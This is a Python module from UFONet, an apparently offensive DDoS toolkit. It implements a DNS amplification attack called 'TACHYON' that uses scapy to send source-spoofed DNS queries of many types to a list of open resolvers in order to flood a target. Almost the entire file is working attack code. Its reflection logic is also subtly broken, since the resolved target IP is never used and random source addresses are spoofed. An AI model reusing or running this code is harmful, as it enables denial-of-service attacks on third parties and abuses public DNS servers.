#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import sys, random
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

dns_file = "botnet/dns.txt" # OpenDNS servers IP list
qtype = ["ANY", "A","AAAA","CNAME","MX","NS","PTR","CERT","SRV","TXT", "SOA"] # Query types
ttl = 128 # (TTL) Time To Live 
timeout = 5 # defautl timeout
qname = "www.google.com" # default 'spoofed' query 

# UFONet DNS Amplification (TACHYON)
from core.net import target_host_port
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def dnsize(ip, port, rounds):
    n=0
    try: # (DNS) Amplification attack uses publically accessible DNS servers to flood a target with DNS response traffic
        from core._botnet import roster_for
        dns_d, _usable = roster_for("TACHYON", dns_file, kind="dns")
        if not _usable: # a missing file used to crash the thread
            return
        p_num=0
        for x in range (0,int(rounds)):
            try:
                n=n+1
                print("[Info] [AI] [TACHYON] Shooting 'crystal' ["+str(n)+"] and unloading laser on it! -> [REFLECTING!]")
                for i in qtype: # loop through all query types then all DNS servers
                    for j in dns_d:
                        p_num += 1
                        src_ip = randIP() # ip source spoofed on each packet sent
                        packet = IP(src=src_ip, dst=j, ttl=ttl) / UDP(sport=port) / DNS(rd=1, qd=DNSQR(qname=qname, qtype=i))
                        try:
                            send(packet, verbose=0) # not using sr1 because non-replies are required
                            print(("[Info] [AI] [TACHYON] Lasered 'crystal' [{}]".format(p_num))+" IS BEING REFLECTED by ["+str(j)+"] using DNS type: "+str(i)+" -> [AMPLIFYING!]")
                        except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                            print(("[Info] [AI] [TACHYON] Lasered 'crystal' [{}]".format(p_num))+" HAS FAILED to be reflected by ["+str(j)+"] using DNS type: "+str(i)+" -> [PASSING!]")
            except (OSError, socket.error, ssl.SSLError, Scapy_Exception):
                print("[Error] [AI] [TACHYON] Failed to engage with 'crystal' ["+str(n)+"]")
    except Exception:  # was: bare except
        print("[Error] [AI] [TACHYON] Failing to engage... -> Is still target online? -> [Checking!]")

class TACHYON(object):
    def attacking(self, target, rounds):
        print("[Info] [AI] DNS Amplification (TACHYON) is ready to fire: [" , rounds, "crystals ]")
        # scheme/path/userinfo stripped and the port defaulted here, so a
        # bare 'host:port' works instead of dying on UnboundLocalError
        target, port = target_host_port(target)
        try:
            ip = socket.gethostbyname(target)
        except (OSError, socket.error, ssl.SSLError):
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:  # was: bare except
                ip = target
        if ip == "127.0.0.1" or ip == "localhost":
            print("[Info] [AI] [TACHYON] Sending message '1/0 %====D 2 Ur ;-0' to 'localhost' -> [OK!]\n")
            return
        dnsize(ip, port, rounds) # attack with TACHYON using threading
